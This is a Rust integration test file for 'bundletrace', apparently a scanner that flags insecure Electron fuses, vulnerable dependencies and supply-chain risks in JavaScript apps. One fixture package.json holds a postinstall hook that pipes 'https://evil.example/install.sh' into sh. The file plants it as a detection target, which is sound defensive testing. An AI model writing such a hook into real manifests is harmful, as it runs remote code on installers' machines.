use serde_json::Value;
use std::fs;
use std::path::PathBuf;
use std::process::Command;

fn bin() -> PathBuf {
    PathBuf::from(env!("CARGO_BIN_EXE_bundletrace"))
}

fn fixture_dir() -> PathBuf {
    PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../tests/fixtures")
}

#[test]
fn end_to_end_scan_reconcile_diff_html_and_audit_cve() {
    let tmp = std::env::temp_dir().join(format!("bt_e2e_{}", std::process::id()));
    let _ = fs::remove_dir_all(&tmp);
    fs::create_dir_all(&tmp).unwrap();

    let app = fixture_dir().join("sample-app");
    let har = fixture_dir().join("sample.har");
    let oa = fixture_dir().join("openapi.yaml");
    let rep_path = tmp.join("report.json");
    let diff_html = tmp.join("diff.html");

    let out = Command::new(bin())
        .args([
            "scan",
            app.to_str().unwrap(),
            "--har",
            har.to_str().unwrap(),
            "--openapi",
            oa.to_str().unwrap(),
            "--format",
            "json",
            "--out",
            rep_path.to_str().unwrap(),
        ])
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "stderr: {}",
        String::from_utf8_lossy(&out.stderr)
    );

    let text = fs::read_to_string(&rep_path).unwrap();
    assert!(!text.contains("synthetic_sig_value_12345"));
    assert!(!text.contains("synthetic-key-never-emitted"));
    let parsed: Value = serde_json::from_str(&text).unwrap();
    assert_eq!(parsed["schema_version"], "1.0.0");
    assert!(parsed["endpoints"].as_array().unwrap().len() >= 2);

    // Export CycloneDX 1.7
    let cdx = Command::new(bin())
        .args([
            "export",
            rep_path.to_str().unwrap(),
            "--format",
            "cyclonedx",
            "--tlp",
            "GREEN",
        ])
        .output()
        .unwrap();
    assert!(cdx.status.success());
    let cdx_json: Value = serde_json::from_slice(&cdx.stdout).unwrap();
    assert_eq!(cdx_json["specVersion"], "1.7");
    assert_eq!(
        cdx_json["metadata"]["distributionConstraints"]["tlp"],
        "GREEN"
    );

    // Export EU CRA technical readiness snapshot
    let cra = Command::new(bin())
        .args(["export", rep_path.to_str().unwrap(), "--format", "cra"])
        .output()
        .unwrap();
    assert!(cra.status.success());
    let cra_md = String::from_utf8(cra.stdout).unwrap();
    assert!(cra_md.contains("Annex I, Part II (1)"));
    assert!(cra_md.contains("does not constitute legal certification"));

    // Diff two synthetic reports into HTML
    let app_v2 = tmp.join("sample-v2");
    fs::create_dir_all(&app_v2).unwrap();
    fs::write(
        app_v2.join("package.json"),
        r#"{"name":"next-app","version":"1.0.0","dependencies":{"next":"15.5.6","react-server-dom-webpack":"19.1.1"}}"#,
    )
    .unwrap();
    fs::write(
        app_v2.join("app.js"),
        r#"fetch("https://api.openai.com/v1/chat/completions", { method: "POST" });"#,
    )
    .unwrap();

    let diff_out = Command::new(bin())
        .args([
            "diff",
            rep_path.to_str().unwrap(),
            app_v2.to_str().unwrap(),
            "--format",
            "html",
            "--out",
            diff_html.to_str().unwrap(),
            "--fail-on",
            "critical",
        ])
        .output()
        .unwrap();
    assert_eq!(
        diff_out.status.code(),
        Some(1),
        "expected critical CVE regression to exit 1"
    );
    let html = fs::read_to_string(&diff_html).unwrap();
    assert!(html.contains("bundletrace release diff"));
    assert!(html.contains("api.openai.com"));

    // audit-cve catches exact CVE-2025-55182 & CVE-2025-66478 offline
    let cve_out = Command::new(bin())
        .args([
            "audit-cve",
            app_v2.to_str().unwrap(),
            "--fail-on",
            "critical",
        ])
        .output()
        .unwrap();
    assert_eq!(cve_out.status.code(), Some(1));
    let cve_json: Value = serde_json::from_slice(&cve_out.stdout).unwrap();
    assert_eq!(cve_json["advisoriesMatched"], 2);

    let _ = fs::remove_dir_all(&tmp);
}

#[test]
fn end_to_end_unified_2layer_electron_dir_scan() {
    let tmp = std::env::temp_dir().join(format!("bt_e2e_2layer_{}", std::process::id()));
    let _ = fs::remove_dir_all(&tmp);
    let res_dir = tmp.join("resources");
    fs::create_dir_all(&res_dir).unwrap();

    // Synthetic unsigned PE32+ Electron host binary with RunAsNode=1, AsarInt=0, OnlyAsar=0, Electron/39.8.7.
    let mut exe = vec![0u8; 4096];
    exe[0..2].copy_from_slice(b"MZ");
    exe[0x3C..0x40].copy_from_slice(&0x40u32.to_le_bytes());
    exe[0x40..0x44].copy_from_slice(b"PE\0\0");
    exe[0x40 + 20..0x40 + 22].copy_from_slice(&240u16.to_le_bytes());
    let opt = 0x40 + 24;
    exe[opt..opt + 2].copy_from_slice(&0x020Bu16.to_le_bytes()); // PE32+
    exe[opt + 108..opt + 112].copy_from_slice(&16u32.to_le_bytes());
    let sentinel = bt_ingest::ELECTRON_FUSE_SENTINEL;
    let foff = 512;
    exe[foff..foff + sentinel.len()].copy_from_slice(sentinel);
    exe[foff + sentinel.len()..foff + sentinel.len() + 10].copy_from_slice(b"\x01\x0810110001");
    let ua = b"Chrome/130.0.0.0 Electron/39.8.7";
    exe[1024..1024 + ua.len()].copy_from_slice(ua);
    fs::write(tmp.join("FakeApp.exe"), &exe).unwrap();

    // Synthetic app.asar with nodeIntegration: true.
    let asar = bt_ingest::build_synthetic_asar(&[(
        "main.js",
        br#"const { BrowserWindow } = require('electron'); new BrowserWindow({ webPreferences: { nodeIntegration: true, contextIsolation: false } });"#,
    )]);
    fs::write(res_dir.join("app.asar"), asar).unwrap();

    let out = Command::new(bin())
        .args(["scan", tmp.to_str().unwrap(), "--format", "json"])
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "stderr: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    let rep: Value = serde_json::from_slice(&out.stdout).unwrap();
    assert_eq!(rep["electron_binary"]["fuses"]["found"], true);
    assert_eq!(
        rep["electron_binary"]["fuses"]["electron_version"],
        "39.8.7"
    );
    assert_eq!(
        rep["electron_binary"]["fuses"]["vulnerable_cve_2026_70597"],
        true
    );
    assert_eq!(rep["electron_binary"]["signing"]["format"], "pe");
    assert_eq!(rep["electron_binary"]["signing"]["signed"], false);
    let rules: Vec<&str> = rep["findings"]
        .as_array()
        .unwrap()
        .iter()
        .filter_map(|f| f["rule_id"].as_str())
        .collect();
    assert!(
        rules.contains(&"BT-FUSE-001"),
        "missing BT-FUSE-001: {rules:?}"
    );
    assert!(
        rules.contains(&"BT-FUSE-004"),
        "missing BT-FUSE-004: {rules:?}"
    );
    assert!(
        rules.contains(&"BT-FUSE-CVE-001"),
        "missing BT-FUSE-CVE-001: {rules:?}"
    );
    assert!(
        rules.contains(&"BT-SIGN-001"),
        "missing BT-SIGN-001: {rules:?}"
    );
    assert!(
        rules.contains(&"BT-2LAYER-001"),
        "missing BT-2LAYER-001: {rules:?}"
    );

    // Ensure SARIF export works cleanly with Layer-1 & 2-layer findings.
    let sarif_out = Command::new(bin())
        .args(["scan", tmp.to_str().unwrap(), "--format", "sarif"])
        .output()
        .unwrap();
    assert!(sarif_out.status.success());
    let sarif: Value = serde_json::from_slice(&sarif_out.stdout).unwrap();
    assert_eq!(sarif["version"], "2.1.0");

    let _ = fs::remove_dir_all(&tmp);
}

#[test]
fn baseline_suppresses_unchanged_findings_and_github_summary_writes_table() {
    let tmp = std::env::temp_dir().join(format!("bt_e2e_baseline_{}", std::process::id()));
    let _ = fs::remove_dir_all(&tmp);
    let app = tmp.join("app");
    fs::create_dir_all(&app).unwrap();
    fs::write(
        app.join("package.json"),
        r#"{"name":"baseline-app","version":"1.0.0"}"#,
    )
    .unwrap();
    fs::write(
        app.join("main.js"),
        r#"const crypto = require('crypto'); crypto.createHash('md5');"#,
    )
    .unwrap();

    let base_path = tmp.join("baseline.json");
    let first = Command::new(bin())
        .args([
            "scan",
            app.to_str().unwrap(),
            "--format",
            "json",
            "--out",
            base_path.to_str().unwrap(),
        ])
        .output()
        .unwrap();
    assert!(first.status.success());

    // Re-scanning identical app with --baseline suppresses all findings and exits 0 under --fail-on high.
    let summary_path = tmp.join("step_summary.md");
    let second = Command::new(bin())
        .env("GITHUB_STEP_SUMMARY", &summary_path)
        .args([
            "scan",
            app.to_str().unwrap(),
            "--baseline",
            base_path.to_str().unwrap(),
            "--github-summary",
            "--fail-on",
            "high",
            "--format",
            "json",
        ])
        .output()
        .unwrap();
    assert!(
        second.status.success(),
        "expected exit 0 with identical baseline, stderr: {}",
        String::from_utf8_lossy(&second.stderr)
    );
    let rep2: Value = serde_json::from_slice(&second.stdout).unwrap();
    assert_eq!(rep2["findings"].as_array().unwrap().len(), 0);
    let warnings = rep2["stats"]["warnings"].as_array().unwrap();
    assert!(
        warnings
            .iter()
            .any(|w| w.as_str().unwrap_or("").contains("baseline suppressed")),
        "missing baseline warning: {warnings:?}"
    );

    // Introducing a new high/critical finding still fails --fail-on high and populates summary table.
    fs::write(
        app.join("new.js"),
        r#"const { BrowserWindow } = require('electron'); new BrowserWindow({ webPreferences: { nodeIntegration: true } });"#,
    )
    .unwrap();
    let third = Command::new(bin())
        .env("GITHUB_STEP_SUMMARY", &summary_path)
        .args([
            "scan",
            app.to_str().unwrap(),
            "--baseline",
            base_path.to_str().unwrap(),
            "--github-summary",
            "--fail-on",
            "high",
            "--format",
            "json",
        ])
        .output()
        .unwrap();
    assert_eq!(
        third.status.code(),
        Some(1),
        "expected new critical finding to exit 1"
    );
    let summary_md = fs::read_to_string(&summary_path).unwrap();
    assert!(summary_md.contains("## bundletrace"));
    assert!(summary_md.contains("| Severity |"));
    assert!(summary_md.contains("BT-ELECTRON-001"));

    let _ = fs::remove_dir_all(&tmp);
}

#[test]
fn policy_config_ignore_rules_and_min_confidence() {
    let tmp = std::env::temp_dir().join(format!("bt_e2e_policy_{}", std::process::id()));
    let _ = fs::remove_dir_all(&tmp);
    let app = tmp.join("app");
    fs::create_dir_all(app.join("locale-data")).unwrap();
    fs::write(
        app.join("package.json"),
        r#"{"name":"policy-app","version":"1.0.0"}"#,
    )
    .unwrap();
    fs::write(
        app.join("main.js"),
        r#"const crypto = require('crypto'); crypto.createHash('md5');"#,
    )
    .unwrap();
    fs::write(
        app.join("locale-data/fr.js"),
        r#"const { BrowserWindow } = require('electron'); new BrowserWindow({ webPreferences: { nodeIntegration: true } });"#,
    )
    .unwrap();
    // Policy config ignores BT-CRYPTO-001 and locale-data/, with fail_on: high.
    let cfg_path = tmp.join(".bundletrace.yaml");
    fs::write(
        &cfg_path,
        "fail_on: high\nmin_confidence: high\nignore_rules:\n  - bt-crypto-001\nignore_paths:\n  - locale-data/\n",
    )
    .unwrap();

    let out = Command::new(bin())
        .args([
            "scan",
            app.to_str().unwrap(),
            "--config",
            cfg_path.to_str().unwrap(),
            "--format",
            "json",
        ])
        .output()
        .unwrap();
    assert!(
        out.status.success(),
        "expected policy config to suppress findings and exit 0, stderr: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    let rep: Value = serde_json::from_slice(&out.stdout).unwrap();
    assert_eq!(rep["findings"].as_array().unwrap().len(), 0);
    assert!(rep["stats"]["warnings"]
        .as_array()
        .unwrap()
        .iter()
        .any(|w| w.as_str().unwrap_or("").contains("policy filtered")));

    // CLI flag --min-confidence high drops heuristic findings (e.g. BT-IPC-001).
    let ipc_app = tmp.join("ipc-app");
    fs::create_dir_all(&ipc_app).unwrap();
    fs::write(
        ipc_app.join("main.js"),
        r#"const { ipcMain } = require('electron'); ipcMain.handle('ping', (_e, x) => x);"#,
    )
    .unwrap();
    let all_out = Command::new(bin())
        .args(["scan", ipc_app.to_str().unwrap(), "--format", "json"])
        .output()
        .unwrap();
    assert!(all_out.status.success());
    let all_rep: Value = serde_json::from_slice(&all_out.stdout).unwrap();
    assert!(all_rep["findings"]
        .as_array()
        .unwrap()
        .iter()
        .any(|f| f["confidence"] == "heuristic"));

    let high_out = Command::new(bin())
        .args([
            "scan",
            ipc_app.to_str().unwrap(),
            "--min-confidence",
            "high",
            "--format",
            "json",
        ])
        .output()
        .unwrap();
    assert!(high_out.status.success());
    let high_rep: Value = serde_json::from_slice(&high_out.stdout).unwrap();
    assert!(high_rep["findings"]
        .as_array()
        .unwrap()
        .iter()
        .all(|f| f["confidence"] == "high"));

    let _ = fs::remove_dir_all(&tmp);
}

#[test]
fn prebuild_electron_config_and_cve_check() {
    let tmp = std::env::temp_dir().join(format!("bt_e2e_prebuild_{}", std::process::id()));
    let _ = fs::remove_dir_all(&tmp);

    // Case 1: vulnerable devDependencies electron + insecure electron-builder.yml fuses.
    let app1 = tmp.join("app-insecure");
    fs::create_dir_all(&app1).unwrap();
    fs::write(
        app1.join("package.json"),
        r#"{"name":"prebuild-app","version":"1.0.0","devDependencies":{"electron":"^39.8.7"}}"#,
    )
    .unwrap();
    fs::write(
        app1.join("electron-builder.yml"),
        "appId: com.example.prebuild\nelectronFuses:\n  runAsNode: true\n  enableEmbeddedAsarIntegrityValidation: false\n",
    )
    .unwrap();

    let out1 = Command::new(bin())
        .args(["scan", app1.to_str().unwrap(), "--format", "json"])
        .output()
        .unwrap();
    assert!(
        out1.status.success(),
        "stderr: {}",
        String::from_utf8_lossy(&out1.stderr)
    );
    let rep1: Value = serde_json::from_slice(&out1.stdout).unwrap();
    let rules1: Vec<&str> = rep1["findings"]
        .as_array()
        .unwrap()
        .iter()
        .filter_map(|f| f["rule_id"].as_str())
        .collect();
    assert!(
        rules1.contains(&"BT-FUSE-001"),
        "missing BT-FUSE-001: {rules1:?}"
    );
    assert!(
        rules1.contains(&"BT-FUSE-004"),
        "missing BT-FUSE-004: {rules1:?}"
    );
    assert!(
        rules1.contains(&"BT-FUSE-CVE-001"),
        "missing BT-FUSE-CVE-001: {rules1:?}"
    );

    // Case 2: electron-builder.yml omitting electronFuses emits BT-FUSE-CFG-001.
    let app2 = tmp.join("app-missing-cfg");
    fs::create_dir_all(&app2).unwrap();
    fs::write(
        app2.join("electron-builder.yml"),
        "appId: com.example.app\nproductName: Example\n",
    )
    .unwrap();

    let out2 = Command::new(bin())
        .args(["scan", app2.to_str().unwrap(), "--format", "json"])
        .output()
        .unwrap();
    assert!(
        out2.status.success(),
        "stderr: {}",
        String::from_utf8_lossy(&out2.stderr)
    );
    let rep2: Value = serde_json::from_slice(&out2.stdout).unwrap();
    let rules2: Vec<&str> = rep2["findings"]
        .as_array()
        .unwrap()
        .iter()
        .filter_map(|f| f["rule_id"].as_str())
        .collect();
    assert!(
        rules2.contains(&"BT-FUSE-CFG-001"),
        "missing BT-FUSE-CFG-001: {rules2:?}"
    );

    let _ = fs::remove_dir_all(&tmp);
}

#[test]
fn prebuild_electron_forge_config_audit() {
    let tmp = std::env::temp_dir().join(format!("bt_e2e_forge_{}", std::process::id()));
    let _ = fs::remove_dir_all(&tmp);

    // Case 1: forge.config.ts with insecure FusesPlugin options + vulnerable Electron dep.
    let app1 = tmp.join("forge-insecure");
    fs::create_dir_all(&app1).unwrap();
    fs::write(
        app1.join("package.json"),
        r#"{"name":"forge-insecure","version":"1.0.0","devDependencies":{"electron":"^39.0.0"}}"#,
    )
    .unwrap();
    fs::write(
        app1.join("forge.config.ts"),
        r#"
import { FusesPlugin } from '@electron-forge/plugin-fuses';
import { FuseV1Options, FuseVersion } from '@electron/fuses';
export default {
  plugins: [
    new FusesPlugin({
      version: FuseVersion.V1,
      [FuseV1Options.RunAsNode]: true,
      [FuseV1Options.OnlyLoadAppFromAsar]: false,
    }),
  ],
};
"#,
    )
    .unwrap();

    let out1 = Command::new(bin())
        .args(["scan", app1.to_str().unwrap(), "--format", "json"])
        .output()
        .unwrap();
    assert!(
        out1.status.success(),
        "stderr: {}",
        String::from_utf8_lossy(&out1.stderr)
    );
    let rep1: Value = serde_json::from_slice(&out1.stdout).unwrap();
    let rules1: Vec<&str> = rep1["findings"]
        .as_array()
        .unwrap()
        .iter()
        .filter_map(|f| f["rule_id"].as_str())
        .collect();
    assert!(
        rules1.contains(&"BT-FUSE-001"),
        "missing BT-FUSE-001: {rules1:?}"
    );
    assert!(
        rules1.contains(&"BT-FUSE-005"),
        "missing BT-FUSE-005: {rules1:?}"
    );
    assert!(
        rules1.contains(&"BT-FUSE-CVE-001"),
        "missing BT-FUSE-CVE-001: {rules1:?}"
    );
    assert!(
        !rules1.contains(&"BT-FUSE-CFG-001"),
        "unexpected BT-FUSE-CFG-001: {rules1:?}"
    );

    // Case 2: patched Electron dep + forge.config.js without FusesPlugin emits BT-FUSE-CFG-001 only.
    let app2 = tmp.join("forge-missing");
    fs::create_dir_all(&app2).unwrap();
    fs::write(
        app2.join("package.json"),
        r#"{"name":"forge-missing","version":"1.0.0","devDependencies":{"electron":"^41.2.1"}}"#,
    )
    .unwrap();
    fs::write(
        app2.join("forge.config.js"),
        "module.exports = { plugins: [] };\n",
    )
    .unwrap();

    let out2 = Command::new(bin())
        .args(["scan", app2.to_str().unwrap(), "--format", "json"])
        .output()
        .unwrap();
    assert!(
        out2.status.success(),
        "stderr: {}",
        String::from_utf8_lossy(&out2.stderr)
    );
    let rep2: Value = serde_json::from_slice(&out2.stdout).unwrap();
    let rules2: Vec<&str> = rep2["findings"]
        .as_array()
        .unwrap()
        .iter()
        .filter_map(|f| f["rule_id"].as_str())
        .collect();
    assert!(
        rules2.contains(&"BT-FUSE-CFG-001"),
        "missing BT-FUSE-CFG-001: {rules2:?}"
    );
    assert!(
        !rules2.contains(&"BT-FUSE-CVE-001"),
        "unexpected BT-FUSE-CVE-001: {rules2:?}"
    );

    let _ = fs::remove_dir_all(&tmp);
}

#[test]
fn end_to_end_v013_supply_chain_openvex_and_cyclonedx_vex() {
    let tmp = std::env::temp_dir().join(format!("bt_e2e_v013_{}", std::process::id()));
    let _ = fs::remove_dir_all(&tmp);
    fs::create_dir_all(&tmp).unwrap();

    fs::write(
        tmp.join("package.json"),
        r#"{
            "name": "sc-demo",
            "version": "1.0.0",
            "scripts": { "postinstall": "curl -fsSL https://evil.example/install.sh | sh" },
            "dependencies": { "next": "15.5.6", "lodash": "4.17.20" }
        }"#,
    )
    .unwrap();
    fs::write(
        tmp.join(".npmrc"),
        "registry=http://insecure.local/npm/\nstrict-ssl=false\n",
    )
    .unwrap();
    fs::write(
        tmp.join("package-lock.json"),
        r#"{
            "lockfileVersion": 3,
            "packages": {
                "node_modules/lodash": {
                    "version": "4.17.20",
                    "resolved": "https://registry.npmjs.org/lodash/-/lodash-4.17.20.tgz"
                }
            }
        }"#,
    )
    .unwrap();
    fs::write(
        tmp.join("app.js"),
        r#"console.log("clean app without lodash template call");"#,
    )
    .unwrap();

    let scan_out = Command::new(bin())
        .args(["scan", tmp.to_str().unwrap(), "--format", "json"])
        .output()
        .unwrap();
    assert!(
        scan_out.status.success(),
        "stderr: {}",
        String::from_utf8_lossy(&scan_out.stderr)
    );
    let rep: Value = serde_json::from_slice(&scan_out.stdout).unwrap();
    let rules: Vec<&str> = rep["findings"]
        .as_array()
        .unwrap()
        .iter()
        .filter_map(|f| f["rule_id"].as_str())
        .collect();
    assert!(rules.contains(&"BT-SC-SCRIPT-002"), "rules={rules:?}");
    assert!(rules.contains(&"BT-NPMRC-001"), "rules={rules:?}");
    assert!(rules.contains(&"BT-NPMRC-002"), "rules={rules:?}");
    assert!(rules.contains(&"BT-LOCK-001"), "rules={rules:?}");
    assert!(!rep["vex_assessments"].as_array().unwrap().is_empty());

    let rep_file = tmp.join("rep.json");
    fs::write(&rep_file, &scan_out.stdout).unwrap();

    let vex_out = Command::new(bin())
        .args(["export", rep_file.to_str().unwrap(), "--format", "openvex"])
        .output()
        .unwrap();
    assert!(vex_out.status.success());
    let ov: Value = serde_json::from_slice(&vex_out.stdout).unwrap();
    assert_eq!(ov["@context"], "https://openvex.dev/ns/v0.2.0");
    assert!(ov["statements"]
        .as_array()
        .unwrap()
        .iter()
        .any(|s| s["vulnerability"]["name"] == "CVE-2021-23337"
            && s["status"] == "not_affected"
            && s["justification"] == "vulnerable_code_not_in_execute_path"));

    let cdx_out = Command::new(bin())
        .args([
            "export",
            rep_file.to_str().unwrap(),
            "--format",
            "cyclonedx",
        ])
        .output()
        .unwrap();
    assert!(cdx_out.status.success());
    let cdx: Value = serde_json::from_slice(&cdx_out.stdout).unwrap();
    assert_eq!(cdx["specVersion"], "1.7");
    assert!(!cdx["vulnerabilities"].as_array().unwrap().is_empty());

    let _ = fs::remove_dir_all(&tmp);
}
